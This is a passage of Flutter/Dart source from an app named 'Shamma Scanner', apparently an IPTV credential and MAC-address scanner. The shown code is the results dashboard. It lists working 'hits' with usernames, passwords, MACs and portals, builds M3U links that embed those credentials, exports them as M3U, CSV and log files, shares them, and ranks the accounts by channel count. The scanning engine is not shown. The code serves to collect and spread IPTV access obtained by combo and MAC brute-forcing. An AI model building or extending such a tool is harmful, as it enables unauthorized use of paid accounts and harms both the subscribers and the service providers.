  /// Ligne STATUS : MAC/combo (blanc) + code HTTP (coloré) sur la même ligne, style proto.
  Widget _statusRow(String mac, String code, Color codeColor) => Padding(
    padding: const EdgeInsets.symmetric(vertical: 2),
    child: Row(children: [
      Icon(Icons.wifi_tethering, size: 13, color: Colors.grey.shade600),
      const SizedBox(width: 6),
      SizedBox(
        width: 90,
        child: Text('Status', style: TextStyle(fontSize: 11, color: Colors.grey.shade500)),
      ),
      Expanded(
        child: Row(children: [
          Flexible(
            child: Text(mac,
              style: const TextStyle(fontSize: 11, color: Colors.white70, fontFamily: 'monospace'),
              overflow: TextOverflow.ellipsis),
          ),
          if (code.isNotEmpty) ...[
            const SizedBox(width: 10),
            Text(code,
              style: TextStyle(fontSize: 11, color: codeColor, fontWeight: FontWeight.bold, fontFamily: 'monospace')),
          ],
        ]),
      ),
    ]),
  );

  Widget _latencyBadge(int ms) {
    final color = ms < 0 ? Colors.grey : ms < 300 ? Colors.greenAccent : ms < 800 ? Colors.orangeAccent : Colors.redAccent;
    final label = ms < 0 ? 'N/A' : '${ms}ms';
    return Container(
      padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 3),
      decoration: BoxDecoration(
        color: color.withValues(alpha: 0.12),
        border: Border.all(color: color.withValues(alpha: 0.5)),
        borderRadius: BorderRadius.circular(6),
      ),
      child: Row(mainAxisSize: MainAxisSize.min, children: [
        Icon(Icons.speed, size: 11, color: color),
        const SizedBox(width: 4),
        Text(label, style: TextStyle(fontSize: 11, color: color, fontWeight: FontWeight.bold)),
      ]),
    );
  }

  // ── Modal détail d'un hit ─────────────────────────────────────
  void _showHitDetail(Map<String, dynamic> hit) {
    final isMag = hit['type'] == 'mag';
    final credential = isMag ? (hit['mac'] ?? '?') : '${hit['user']} : ${hit['pass']}';
    final proxyUsed = hit['proxy_used']?.toString() ?? '';
    final macDecode = hit['mac']?.toString() ?? '?';
    final liveCount = hit['live']?.toString() ?? '0';
    final vodCount = hit['vod']?.toString() ?? '0';
    final seriesCount = hit['series']?.toString() ?? '0';
    final portalDisplayUrl = hit['host']?.toString() ?? '?';
    final m3u = isMag
        ? (hit['m3u'] ?? (hit['user'] != null ? '${hit['host']}/get.php?username=${hit['user']}&password=${hit['pass']}&type=m3u_plus' : null))
        : '${hit['host']}/get.php?username=${hit['user']}&password=${hit['pass']}&type=m3u_plus';
    // Lien M3U/Xtream réellement utilisable ? Portail MAG pur = non (lecture via MAC).
    final bool xtUsable = !isMag || hit['xtream_supported'] == true;

    // v6.9.70 — Comptage précis à la demande (bouton dans la fiche).
    bool countLoading = false;
    MediaCounts? exact;

    showModalBottomSheet(
      context: context,
      isScrollControlled: true,
      backgroundColor: const Color(0xFF0D1A2A),
      shape: const RoundedRectangleBorder(
        borderRadius: BorderRadius.vertical(top: Radius.circular(16)),
      ),
      builder: (_) => StatefulBuilder(builder: (ctx, setSheet) => DraggableScrollableSheet(
        expand: false,
        initialChildSize: 0.6,
        maxChildSize: 0.9,
        builder: (_, ctrl) => ListView(
          controller: ctrl,
          padding: const EdgeInsets.all(20),
          children: [
            Center(child: Container(width: 40, height: 4,
                decoration: BoxDecoration(color: Colors.grey.shade700, borderRadius: BorderRadius.circular(2)))),
            const SizedBox(height: 16),
            Row(children: [
              Container(
                padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 4),
                decoration: BoxDecoration(
                  color: isMag ? Colors.blue : Colors.deepPurple,
                  borderRadius: BorderRadius.circular(6),
                ),
                child: Text(isMag ? 'MAG / STALKER' : 'XTREAM',
                    style: const TextStyle(color: Colors.white, fontWeight: FontWeight.bold, fontSize: 11)),
              ),
              const SizedBox(width: 10),
              Expanded(child: Text(t('dash_hit_detail'),
                  style: const TextStyle(color: Colors.white, fontSize: 16, fontWeight: FontWeight.bold))),
              ...() {
                final h = _hitHealth(hit);
                if (h.emoji.isEmpty) return const <Widget>[];
                return [
                  Container(
                    padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 4),
                    decoration: BoxDecoration(
                      color: h.color.withValues(alpha: 0.14),
                      borderRadius: BorderRadius.circular(6),
                      border: Border.all(color: h.color.withValues(alpha: 0.5), width: 0.8),
                    ),
                    child: Text('${h.emoji} ${h.label}',
                        style: TextStyle(color: h.color, fontSize: 11, fontWeight: FontWeight.bold)),
                  ),
                ];
              }(),
            ]),
            const SizedBox(height: 16),
            _hitDetailRow('Credential', credential, Colors.greenAccent),
            _hitDetailRow('Portail', hit['host']?.toString() ?? '?', Colors.yellow),
            if (proxyUsed.isNotEmpty) _hitDetailRow('Proxy', proxyUsed, Colors.purpleAccent),
            _hitDetailRow('Expire', hit['exp']?.toString() ?? '?', Colors.orangeAccent),
            const SizedBox(height: 8),
            Align(
              alignment: Alignment.centerLeft,
              child: OutlinedButton.icon(
                icon: const Icon(Icons.dvr, size: 15, color: Colors.tealAccent),
                label: Text(t('dash_copy_config'),
                    style: const TextStyle(color: Colors.tealAccent, fontSize: 12)),
                style: OutlinedButton.styleFrom(
                  side: const BorderSide(color: Colors.tealAccent, width: 0.7),
                  padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 6),
                  shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(8)),
                ),
                onPressed: () => _copyPortalConfig(hit),
              ),
            ),
            const SizedBox(height: 4),
            // ── Live / VOD / Séries : exact si compté, sinon bouquets ──
            _hitDetailRow(
              'Live',
              exact != null ? '${exact!.live}' : '${liveCount} ${t('dash_count_bouquets')}',
              exact != null ? Colors.greenAccent : Colors.cyanAccent,
            ),
            _hitDetailRow(
              'VOD',
              exact != null ? '${exact!.vod}' : '${vodCount} ${t('dash_count_bouquets')}',
              exact != null ? Colors.greenAccent : Colors.cyanAccent,
            ),
            _hitDetailRow(
              'Séries',
              exact != null ? '${exact!.series}' : '${seriesCount} ${t('dash_count_bouquets')}',
              exact != null ? Colors.greenAccent : Colors.cyanAccent,
            ),
            const SizedBox(height: 6),
            // Bouton « Compter précisément » / spinner / résultat
            if (exact == null)
              Center(
                child: countLoading
                    ? Row(mainAxisSize: MainAxisSize.min, children: [
                        const SizedBox(width: 16, height: 16,
                            child: CircularProgressIndicator(strokeWidth: 2, color: Colors.cyanAccent)),
                        const SizedBox(width: 8),
                        Text(t('dash_count_loading'),
                            style: const TextStyle(color: Colors.cyanAccent, fontSize: 12)),
                      ])
                    : TextButton.icon(
                        icon: const Icon(Icons.query_stats, size: 16, color: Colors.cyanAccent),
                        label: Text(t('dash_count_exact_btn'),
                            style: const TextStyle(color: Colors.cyanAccent, fontSize: 12)),
                        onPressed: () async {
                          setSheet(() => countLoading = true);
                          final r = await MediaCounterService.countExact(hit);
                          setSheet(() { countLoading = false; exact = r; });
                        },
                      ),
              )
            else if (exact!.error != null)
              Padding(
                padding: const EdgeInsets.only(top: 2),
                child: Text('⚠ ${exact!.error}',
                    style: const TextStyle(color: Colors.orangeAccent, fontSize: 11)),
              ),
            // ── Catégories ──────────────────────────────────────────────────
            () {
              final liveCats  = hit['live_cats']   as List? ?? [];
              final vodCats   = hit['vod_cats']    as List? ?? [];
              final seriesCats= hit['series_cats'] as List? ?? [];
              if (liveCats.isEmpty && vodCats.isEmpty && seriesCats.isEmpty) return const SizedBox.shrink();
              return Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
                const SizedBox(height: 10),
                const Divider(color: Colors.white12),
                const SizedBox(height: 4),
                Text(t('dash_categories'),
                    style: TextStyle(fontSize: 11, color: Colors.grey.shade500, letterSpacing: 0.5)),
                const SizedBox(height: 8),
                if (liveCats.isNotEmpty) _buildCatChips('📺 Live', liveCats.cast<String>(), Colors.cyanAccent),
                if (vodCats.isNotEmpty)  _buildCatChips('🎬 VOD',  vodCats.cast<String>(), Colors.pinkAccent),
                if (seriesCats.isNotEmpty) _buildCatChips('📼 Séries', seriesCats.cast<String>(), Colors.purpleAccent),
                // ── Pays détectés ───────────────────────────────────────────
                () {
                  final countryMap = _detectCountries(liveCats);
                  if (countryMap.isEmpty) return const SizedBox.shrink();
                  return Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
                    const SizedBox(height: 8),
                    const Divider(color: Colors.white12),
                    const SizedBox(height: 4),
                    Text(t('dash_countries_detected'),
                        style: TextStyle(fontSize: 11, color: Colors.grey.shade500, letterSpacing: 0.5)),
                    const SizedBox(height: 6),
                    Wrap(
                      spacing: 6,
                      runSpacing: 4,
                      children: countryMap.entries.map((e) => Container(
                        padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 4),
                        decoration: BoxDecoration(
                          color: Colors.blueGrey.withValues(alpha: 0.18),
                          borderRadius: BorderRadius.circular(5),
                          border: Border.all(color: Colors.blueGrey.withValues(alpha: 0.4), width: 0.7),
                        ),
                        child: Text('${e.key}  ${e.value} cat.',
                            style: const TextStyle(color: Colors.blueGrey, fontSize: 11)),
                      )).toList(),
                    ),
                    const SizedBox(height: 4),
                  ]);
                }(),
                const SizedBox(height: 4),
              ]);
            }(),
            if (isMag) ...[
              if (hit['user'] != null) _hitDetailRow('Username', hit['user'].toString(), Colors.white),
              if (hit['pass'] != null) _hitDetailRow('Password', hit['pass'].toString(), Colors.white),
              // ── Scan Info complet ──────────────────────────────────────
              const SizedBox(height: 10),
              const Divider(color: Colors.white12),
              const SizedBox(height: 6),
              Row(children: [
                const Icon(Icons.info_outlined, color: Colors.cyanAccent, size: 14),
                const SizedBox(width: 6),
                Text('✬ 𝕾𝖈𝖆𝖚 𝕴𝖓𝖋𝖔 ✬',
                    style: TextStyle(fontSize: 11, color: Colors.cyanAccent, fontWeight: FontWeight.bold, letterSpacing: 0.5)),
              ]),
              const SizedBox(height: 8),
              _scanInfoLine('🧬 Portal Type', hit['host']?.toString() ?? '?'),
              _scanInfoLine('🌐 Real URL', (hit['host']?.toString() ?? '?').replaceFirst('/server/load.php', '/')),
              Row(children: [
                Expanded(child: _scanInfoLine('🗺️ Country', hit['country']?.toString() ?? '?', isHalf: true)),
                Expanded(child: _scanInfoLine('⚡️ Latence', '${hit['latency_ms']?.toString() ?? '?'}ms', isHalf: true)),
              ]),
              const SizedBox(height: 6),
              _scanInfoLine('🌍️ Portal URL', hit['portal_url']?.toString() ?? portalDisplayUrl),
              _scanInfoLine('🔑 MAC', macDecode),
              const SizedBox(height: 6),
              _scanInfoLine('📡 Stream', 'Flux actif ✅'),
              _scanInfoLine('📽 Media', 'Live: $liveCount · VOD: $vodCount · Séries: $seriesCount'),
              const SizedBox(height: 4),
            ],
            if (m3u != null) ...[
              const SizedBox(height: 10),
              const Divider(color: Colors.white12),
              const SizedBox(height: 6),
              if (xtUsable) ...[
                Text(t('dash_m3u_link'), style: TextStyle(fontSize: 11, color: Colors.grey.shade500)),
                const SizedBox(height: 4),
                Container(
                  padding: const EdgeInsets.all(10),
                  decoration: BoxDecoration(
                    color: Colors.white.withValues(alpha: 0.04),
                    borderRadius: BorderRadius.circular(6),
                    border: Border.all(color: Colors.white12),
                  ),
                  child: Text(m3u, style: const TextStyle(fontFamily: 'monospace', fontSize: 11, color: Colors.white70)),
                ),
                const SizedBox(height: 10),
                Row(children: [
                  Expanded(
                    child: ElevatedButton.icon(
                      icon: const Icon(Icons.copy, size: 16),
                      label: Text(t('dash_copy_m3u_btn')),
                      style: ElevatedButton.styleFrom(backgroundColor: Colors.teal[700]),
                      onPressed: () {
                        Clipboard.setData(ClipboardData(text: m3u));
                        ScaffoldMessenger.of(context).showSnackBar(
                          SnackBar(content: Text(t('dash_m3u_copied')), duration: const Duration(seconds: 2)),
                        );
                      },
                    ),
                  ),
                  const SizedBox(width: 10),
                  Expanded(
                    child: ElevatedButton.icon(
                      icon: const Icon(Icons.share, size: 16),
                      label: Text(t('share')),
                      style: ElevatedButton.styleFrom(backgroundColor: Colors.indigo[700]),
                      onPressed: () => Share.share('$credential\n$m3u'),
                    ),
                  ),
                ]),
              ] else
                Container(
                  padding: const EdgeInsets.all(10),
                  decoration: BoxDecoration(
                    color: Colors.amber.withValues(alpha: 0.10),
                    borderRadius: BorderRadius.circular(6),
                    border: Border.all(color: Colors.amber.withValues(alpha: 0.4), width: 0.7),
                  ),
                  child: Row(children: [
                    const Icon(Icons.info_outline, size: 16, color: Colors.amberAccent),
                    const SizedBox(width: 8),
                    Expanded(
                      child: Text(t('dash_mag_no_m3u'),
                          style: const TextStyle(color: Colors.amberAccent, fontSize: 11)),
                    ),
                  ]),
                ),
              const SizedBox(height: 10),
              SizedBox(
                width: double.infinity,
                child: ElevatedButton.icon(
                  icon: const Icon(Icons.play_circle_fill, size: 20, color: Colors.black),
                  label: Text(t('open_player'),
                      style: const TextStyle(color: Colors.black, fontWeight: FontWeight.bold, letterSpacing: 1)),
                  style: ElevatedButton.styleFrom(
                    backgroundColor: Colors.cyanAccent,
                    padding: const EdgeInsets.symmetric(vertical: 14),
                    shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(10)),
                  ),
                  onPressed: () {
                    Navigator.pop(context);
                    Navigator.push(context, MaterialPageRoute(
                      builder: (_) => PlayerScreen(hit: hit, language: widget.language),
                    ));
                  },
                ),
              ),
            ],
          ],
        ),
      )),
    );
  }

  Widget _buildCatChips(String title, List<String> cats, Color accent) {
    const maxVisible = 20;
    final shown = cats.length > maxVisible ? cats.sublist(0, maxVisible) : cats;
    return Padding(
      padding: const EdgeInsets.only(bottom: 8),
      child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
        Text(title, style: TextStyle(fontSize: 10, color: accent.withValues(alpha: 0.8), fontWeight: FontWeight.bold)),
        const SizedBox(height: 4),
        Wrap(spacing: 4, runSpacing: 4, children: [
          ...shown.map((c) => Container(
            padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 2),
            decoration: BoxDecoration(
              color: accent.withValues(alpha: 0.08),
              border: Border.all(color: accent.withValues(alpha: 0.3)),
              borderRadius: BorderRadius.circular(4),
            ),
            child: Text(c, style: TextStyle(fontSize: 9, color: accent.withValues(alpha: 0.9))),
          )),
          if (cats.length > maxVisible) Container(
            padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 2),
            decoration: BoxDecoration(
              color: Colors.white.withValues(alpha: 0.05),
              borderRadius: BorderRadius.circular(4),
            ),
            child: Text('+${cats.length - maxVisible}', style: const TextStyle(fontSize: 9, color: Colors.white38)),
          ),
        ]),
      ]),
    );
  }

  Widget _scanInfoLine(String label, String value, {bool isHalf = false}) {
    return Padding(
      padding: const EdgeInsets.symmetric(vertical: 2),
      child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
        Text(label, style: const TextStyle(color: Colors.grey, fontSize: 9, letterSpacing: 0.5, fontWeight: FontWeight.w600)),
        const SizedBox(height: 1),
        Text(value,
            style: const TextStyle(color: Colors.cyanAccent, fontSize: 10, fontFamily: 'monospace'),
            overflow: TextOverflow.ellipsis, maxLines: 2),
      ]),
    );
  }

  Widget _hitDetailRow(String label, String value, Color valueColor) {
    return Padding(
      padding: const EdgeInsets.symmetric(vertical: 4),
      child: Row(children: [
        SizedBox(width: 72, child: Text(label, style: TextStyle(fontSize: 11, color: Colors.grey.shade500))),
        Expanded(
          child: Text(value,
              style: TextStyle(fontSize: 12, color: valueColor, fontFamily: 'monospace'),
              overflow: TextOverflow.ellipsis),
        ),
        IconButton(
          icon: const Icon(Icons.copy, size: 14, color: Colors.grey),
          onPressed: () => Clipboard.setData(ClipboardData(text: value)),
          padding: EdgeInsets.zero,
          constraints: const BoxConstraints(),
          splashRadius: 14,
        ),
      ]),
    );
  }

  // ── Export M3U ───────────────────────────────────────────────────────────
  Future<void> _exportM3u() async {
    if (_foundHits.isEmpty) return;
    final buffer = StringBuffer('#EXTM3U\n');
    for (final h in _foundHits) {
      final server = h['host']?.toString() ?? widget.server;
      final exp = h['exp']?.toString() ?? '';
      if (h['type'] == 'mag') {
        final user = h['user']?.toString();
        final pass = h['pass']?.toString();
        if (user != null && pass != null) {
          buffer.writeln('#EXTINF:-1 tvg-id="mag" tvg-name="MAG-${h['mac'] ?? user}",MAG ${h['mac'] ?? user} | Exp: $exp');
          buffer.writeln('$server/get.php?username=$user&password=$pass&type=m3u_plus');
        }
      } else {
        final user = h['user']?.toString() ?? '';
        final pass = h['pass']?.toString() ?? '';
        final type = h['hit_type']?.toString() ?? 'XTREAM';
        buffer.writeln('#EXTINF:-1 tvg-id="xtream" tvg-name="$type-$user",[$type] $user | Exp: $exp');
        buffer.writeln('$server/get.php?username=$user&password=$pass&type=m3u_plus');
      }
    }
    try {
      final base = await getHitsBaseDir();
      final dir = Directory(base);
      if (!dir.existsSync()) dir.createSync(recursive: true);
      final ts = DateTime.now().millisecondsSinceEpoch;
      final file = File('${dir.path}/hits_$ts.m3u');
      await file.writeAsString(buffer.toString());
      await Share.shareXFiles([XFile(file.path)], subject: 'Hits M3U — $_hits hits');
    } catch (e) {
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text('Erreur export M3U : $e')));
    }
  }

  // ── Export log complet ────────────────────────────────────────────────────
  Future<void> _exportFullLog() async {
    if (_liveLogs.isEmpty) return;
    final buffer = StringBuffer('=== Shamma Scanner Log — ${DateTime.now()} ===\n\n');
    for (final log in _liveLogs.reversed) {
      final ts = DateTime.fromMillisecondsSinceEpoch(log['ts'] as int);
      final hm = '${ts.hour.toString().padLeft(2,'0')}:${ts.minute.toString().padLeft(2,'0')}:${ts.second.toString().padLeft(2,'0')}';
      final type = (log['type'] as String).toUpperCase().padRight(8);
      final code = (log['code'] as String).padRight(6);
      buffer.writeln('[$hm] $type $code  ${log['combo']}');
    }
    buffer.writeln('\n--- Résumé ---');
    buffer.writeln('Testés : $_tested | Hits : $_hits | Expirés : $_expired | Invalides : $_invalid | Erreurs : $_errors');
    try {
      final base = await getHitsBaseDir();
      final dir = Directory(base);
      if (!dir.existsSync()) dir.createSync(recursive: true);
      final ts = DateTime.now().millisecondsSinceEpoch;
      final file = File('${dir.path}/log_$ts.txt');
      await file.writeAsString(buffer.toString());
      await Share.shareXFiles([XFile(file.path)], subject: 'Log scan — $_tested testés');
    } catch (e) {
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text('Erreur export log : $e')));
    }
  }

  // ── Filtre hits ───────────────────────────────────────────────────────────
  List<Map<String, dynamic>> get _filteredHits {
    var list = List<Map<String, dynamic>>.from(_foundHits);
    // Recherche texte (portail, pays, MAC, user/pass, bouquets) — v6.9.74
    final q = _hitSearch.trim().toLowerCase();
    if (q.isNotEmpty) {
      list = list.where((h) {
        final host = (h['host'] ?? widget.server).toString().toLowerCase();
        final country = (h['country'] ?? '').toString().toLowerCase();
        final mac = (h['mac'] ?? '').toString().toLowerCase();
        final user = (h['user'] ?? '').toString().toLowerCase();
        final pass = (h['pass'] ?? '').toString().toLowerCase();
        final cats = (h['live_cats'] as List? ?? []).join(' ').toLowerCase();
        return host.contains(q) || country.contains(q) || mac.contains(q) ||
            user.contains(q) || pass.contains(q) || cats.contains(q);
      }).toList();
    }
    // Smart bouquet : ne garder que les hits qui ont au moins 1 chaîne live
    if (_smartBouquetOnly) {
      list = list.where((h) {
        final live = int.tryParse(h['live']?.toString() ?? '0') ?? 0;
        return live > 0;
      }).toList();
    }
    // Filtre minimum chaînes live
    if (_minLiveFilter > 0) {
      list = list.where((h) {
        final live = int.tryParse(h['live']?.toString() ?? '0') ?? 0;
        return live >= _minLiveFilter;
      }).toList();
    }
    // Filtre langue/pays multi-sélection
    if (!_hitLangFilters.contains('ALL') && _hitLangFilters.isNotEmpty) {
      list = list.where((h) {
        final cats = (h['live_cats'] as List? ?? []).join(' ').toUpperCase();
        final host = (h['host'] ?? widget.server).toString().toUpperCase();
        return _hitLangFilters.any((kw) => cats.contains(kw) || host.contains(kw));
      }).toList();
    }
    // Filtre « expire bientôt » : garde les hits qui expirent dans <30j (non expirés)
    if (_expireSoonOnly) {
      list = list.where((h) {
        final d = _expiryDaysLeft(h['exp']?.toString());
        return d != null && d > 0 && d <= 30;
      }).toList();
    }
    // Déduplication par hôte
    if (_dedupByHost) {
      final seen = <String>{};
      list = list.where((h) {
        final host = (h['host'] ?? widget.server).toString().toLowerCase();
        return seen.add(host);
      }).toList();
    }
    // Tri (v6.9.69)
    if (_hitSortOrder == 'live_desc') {
      list.sort((a, b) {
        final la = int.tryParse(a['live']?.toString() ?? '0') ?? 0;
        final lb = int.tryParse(b['live']?.toString() ?? '0') ?? 0;
        return lb.compareTo(la);
      });
    } else if (_hitSortOrder == 'vod_desc') {
      list.sort((a, b) {
        final va = (int.tryParse(a['vod']?.toString() ?? '0') ?? 0) + (int.tryParse(a['series']?.toString() ?? '0') ?? 0);
        final vb = (int.tryParse(b['vod']?.toString() ?? '0') ?? 0) + (int.tryParse(b['series']?.toString() ?? '0') ?? 0);
        return vb.compareTo(va);
      });
    } else if (_hitSortOrder == 'exp_desc') {
      int expMs(Map h) {
        final raw = h['exp']?.toString() ?? '';
        if (raw.isEmpty || raw == '?') return -1;
        final n = int.tryParse(raw);
        if (n != null) return n > 10000000000 ? n : n * 1000;
        try { return DateTime.parse(raw).millisecondsSinceEpoch; } catch (_) {}
        return 0;
      }
      list.sort((a, b) => expMs(b).compareTo(expMs(a)));
    }
    return list;
  }

  static const _kLangFilters = [
    'ALL', 'FR', 'BE', 'MA', 'DZ', 'TN', 'AR', 'EN', 'ES', 'IT', 'DE', 'PT', 'TR',
  ];

  Future<void> _shareHitsFile() async {
    try {
      final base = await getHitsBaseDir();
      // Chercher le premier fichier hits.txt dans les sous-dossiers
      final baseDir = Directory(base);
      if (!await baseDir.exists()) {
        if (mounted) ScaffoldMessenger.of(context).showSnackBar(
          const SnackBar(content: Text('Fichier hits introuvable.')));
        return;
      }
      final hits = baseDir.listSync(recursive: true)
          .whereType<File>()
          .where((f) => f.path.endsWith('.txt') && !f.path.contains('log_') && !f.path.contains('MultiScan'))
          .toList();
      if (hits.isEmpty) {
        if (mounted) ScaffoldMessenger.of(context).showSnackBar(
          const SnackBar(content: Text('Fichier hits introuvable.')));
        return;
      }
      await Share.shareXFiles(
        hits.map((f) => XFile(f.path)).toList(),
        subject: 'Hits Shamma Scanner V5 — $_hits hits',
      );
    } catch (e) {
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('Erreur partage : $e')));
    }
  }

  Future<void> _exportCsv() async {
    if (_foundHits.isEmpty) return;
    final buffer = StringBuffer();
    buffer.writeln('type,user,pass,mac,live,vod,series,expiry,server');
    for (final h in _foundHits) {
      buffer.writeln([
        h['type'] ?? '',
        h['user'] ?? '',
        h['pass'] ?? '',
        h['mac'] ?? '',
        h['live'] ?? '0',
        h['vod'] ?? '0',
        h['series'] ?? '0',
        h['exp'] ?? '',
        h['server'] ?? widget.server,
      ].map((v) => '"${v.toString().replaceAll('"', '""')}"').join(','));
    }
    try {
      final base = await getHitsBaseDir();
      final dir = Directory(base);
      if (!dir.existsSync()) dir.createSync(recursive: true);
      final file = File('${dir.path}/hits_${DateTime.now().millisecondsSinceEpoch}.csv');
      await file.writeAsString(buffer.toString());
      await Share.shareXFiles([XFile(file.path)], subject: 'Hits CSV — $_hits hits');
    } catch (e) {
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('Erreur export CSV : $e')));
    }
  }

  Widget _miniStatBadge(String emoji, String count, Color color) {
    return Container(
      padding: const EdgeInsets.symmetric(horizontal: 5, vertical: 2),
      decoration: BoxDecoration(
        color: color.withValues(alpha: 0.12),
        borderRadius: BorderRadius.circular(4),
        border: Border.all(color: color.withValues(alpha: 0.35), width: 0.5),
      ),
      child: Row(mainAxisSize: MainAxisSize.min, children: [
        Text(emoji, style: const TextStyle(fontSize: 10)),
        const SizedBox(width: 3),
        Text(count, style: TextStyle(color: color, fontSize: 10, fontWeight: FontWeight.bold)),
      ]),
    );
  }

  // Stat strip cell (used in horizontal bandeau)
  Widget _buildStatCell(String value, String label, Color color) {
    return Padding(
      padding: const EdgeInsets.symmetric(vertical: 12, horizontal: 8),
      child: Column(mainAxisSize: MainAxisSize.min, children: [
        Text(
          value,
          style: TextStyle(
            color: color,
            fontSize: 22,
            fontWeight: FontWeight.bold,
            fontFamily: 'monospace',
          ),
          overflow: TextOverflow.ellipsis,
        ),
        const SizedBox(height: 2),
        Text(
          label,
          style: TextStyle(color: Colors.white38, fontSize: 9, letterSpacing: 1.1),
          textAlign: TextAlign.center,
        ),
      ]),
    );
  }

  Widget _liveStatMini(String value, String label, Color color) => Column(
    crossAxisAlignment: CrossAxisAlignment.center,
    mainAxisSize: MainAxisSize.min,
    children: [
      Text(value, style: TextStyle(color: color, fontSize: 14, fontWeight: FontWeight.bold)),
      Text(label, style: const TextStyle(color: Colors.white38, fontSize: 8, letterSpacing: 0.8)),
    ],
  );

  // ── Helpers visuels — Tier + Expiry ─────────────────────────────────────

  ({String label, Color color}) _hitTier(Map<String, dynamic> hit) {
    final live = int.tryParse(hit['live']?.toString() ?? '0') ?? 0;
    final hitT = hit['hit_type']?.toString() ?? '';
    if (live >= 500 || hitT == 'FULL') return (label: 'GOLD', color: const Color(0xFFFFD700));
    if (live >= 100) return (label: 'SILVER', color: const Color(0xFF9DB4C0));
    if (live >= 20)  return (label: 'BRONZE', color: const Color(0xFFCD7F32));
    return (label: '', color: Colors.transparent);
  }

  // ── Santé & expiration (v6.9.72) ────────────────────────────────────────
  static const Map<String, int> _monthNames = {
    'january': 1, 'february': 2, 'march': 3, 'april': 4, 'may': 5, 'june': 6,
    'july': 7, 'august': 8, 'september': 9, 'october': 10, 'november': 11, 'december': 12,
  };

  /// Parse une date d'expiration dans les formats rencontrés : timestamp Unix,
  /// ISO, jj/mm/aaaa (le plus courant après normalisation), ou texte serveur
  /// anglais « October 20, 2027 ». Renvoie null si inconnue/illimitée.
  DateTime? _parseExpiry(String? raw) {
    if (raw == null) return null;
    final s = raw.trim();
    if (s.isEmpty) return null;
    final low = s.toLowerCase();
    if (low.contains('unlimited') || low.contains('illimit')) return null;
    if (low == 'inconnu' || low == 'inconnue' || low == 'n/a' || low == '?') return null;
    final ts = int.tryParse(s.split('(').first.trim());
    if (ts != null && ts > 946684800) return DateTime.fromMillisecondsSinceEpoch(ts * 1000);
    final iso = DateTime.tryParse(s);
    if (iso != null) return iso;
    final dm = RegExp(r'(\d{1,4})[/\-](\d{1,2})[/\-](\d{1,4})').firstMatch(s);
    if (dm != null) {
      final a = int.parse(dm.group(1)!), b = int.parse(dm.group(2)!), c = int.parse(dm.group(3)!);
      try { return a > 31 ? DateTime(a, b, c) : DateTime(c, b, a); } catch (_) {}
    }
    final em = RegExp(r'([a-zéû]+)\s+(\d{1,2}),?\s+(\d{4})').firstMatch(low);
    if (em != null) {
      final mo = _monthNames[em.group(1)];
      if (mo != null) { try { return DateTime(int.parse(em.group(3)!), mo, int.parse(em.group(2)!)); } catch (_) {} }
    }
    return null;
  }

  int? _expiryDaysLeft(String? raw) {
    final dt = _parseExpiry(raw);
    if (dt == null) return null;
    return dt.difference(DateTime.now()).inDays;
  }

  /// Santé de connexion : le flux marche-t-il vraiment, et le compte est-il
  /// encore valide ? Distinct du tier (qui mesure la richesse de contenu).
  ({String emoji, String label, Color color}) _hitHealth(Map<String, dynamic> hit) {
    final tests = hit['stream_tests'] as Map?;
    final ts = (tests?['ts'] ?? '').toString().toLowerCase();
    final flux = (hit['flux_status'] ?? '').toString().toLowerCase();
    final days = _expiryDaysLeft(hit['exp']?.toString());
    final dead = ts.contains('inactif') || ts.contains('timeout');
    final active = ts.contains('actif') || flux.contains('actif') || flux.contains('✅') ||
        flux.contains('302') || flux.contains('200');
    if ((days != null && days <= 0) || dead) {
      return (emoji: '🔴', label: t('dash_health_low'), color: Colors.redAccent);
    }
    if (days != null && days <= 7) {
      return (emoji: '🟡', label: t('dash_health_mid'), color: Colors.amberAccent);
    }
    if (active) return (emoji: '🟢', label: t('dash_health_good'), color: Colors.greenAccent);
    return (emoji: '', label: '', color: Colors.transparent);
  }

  List<Widget> _healthBadgeWidgets(Map<String, dynamic> hit) {
    final h = _hitHealth(hit);
    if (h.emoji.isEmpty) return [];
    return [
      const SizedBox(width: 5),
      Text(h.emoji, style: const TextStyle(fontSize: 11)),
    ];
  }

  /// Bloc config prêt à coller dans un lecteur externe (TiviMate, boîtier…).
  /// MAG : Portail + MAC (+ token). Xtream : Host + user/pass (+ M3U).
  String _buildPortalConfigBlock(Map<String, dynamic> hit) {
    final isMag = hit['type'] == 'mag';
    final host = (hit['host'] ?? '').toString();
    final b = StringBuffer();
    if (isMag) {
      final portal = (hit['portal_url']?.toString().isNotEmpty == true)
          ? hit['portal_url'].toString()
          : host;
      b.writeln('Portal: $portal');
      b.writeln('MAC: ${hit['mac'] ?? ''}');
      final tok = hit['token']?.toString() ?? '';
      if (tok.isNotEmpty) b.writeln('Token: $tok');
      final u = hit['user']?.toString() ?? '';
      final p = hit['pass']?.toString() ?? '';
      if (u.isNotEmpty && p.isNotEmpty) {
        b.writeln('Username: $u');
        b.writeln('Password: $p');
      }
    } else {
      b.writeln('Host: $host');
      b.writeln('Username: ${hit['user'] ?? ''}');
      b.writeln('Password: ${hit['pass'] ?? ''}');
      final m3u = hit['m3u']?.toString() ?? '';
      if (m3u.isNotEmpty) b.writeln('M3U: $m3u');
    }
    final exp = hit['exp']?.toString() ?? '';
    if (exp.isNotEmpty && exp != '?') b.writeln('Expire: $exp');
    return b.toString().trim();
  }

  void _copyPortalConfig(Map<String, dynamic> hit) {
    Clipboard.setData(ClipboardData(text: _buildPortalConfigBlock(hit)));
    ScaffoldMessenger.of(context).showSnackBar(
      SnackBar(content: Text(t('dash_config_copied')), duration: const Duration(seconds: 1), backgroundColor: Colors.teal),
    );
  }

  double _expiryProgress(String? expiry) {
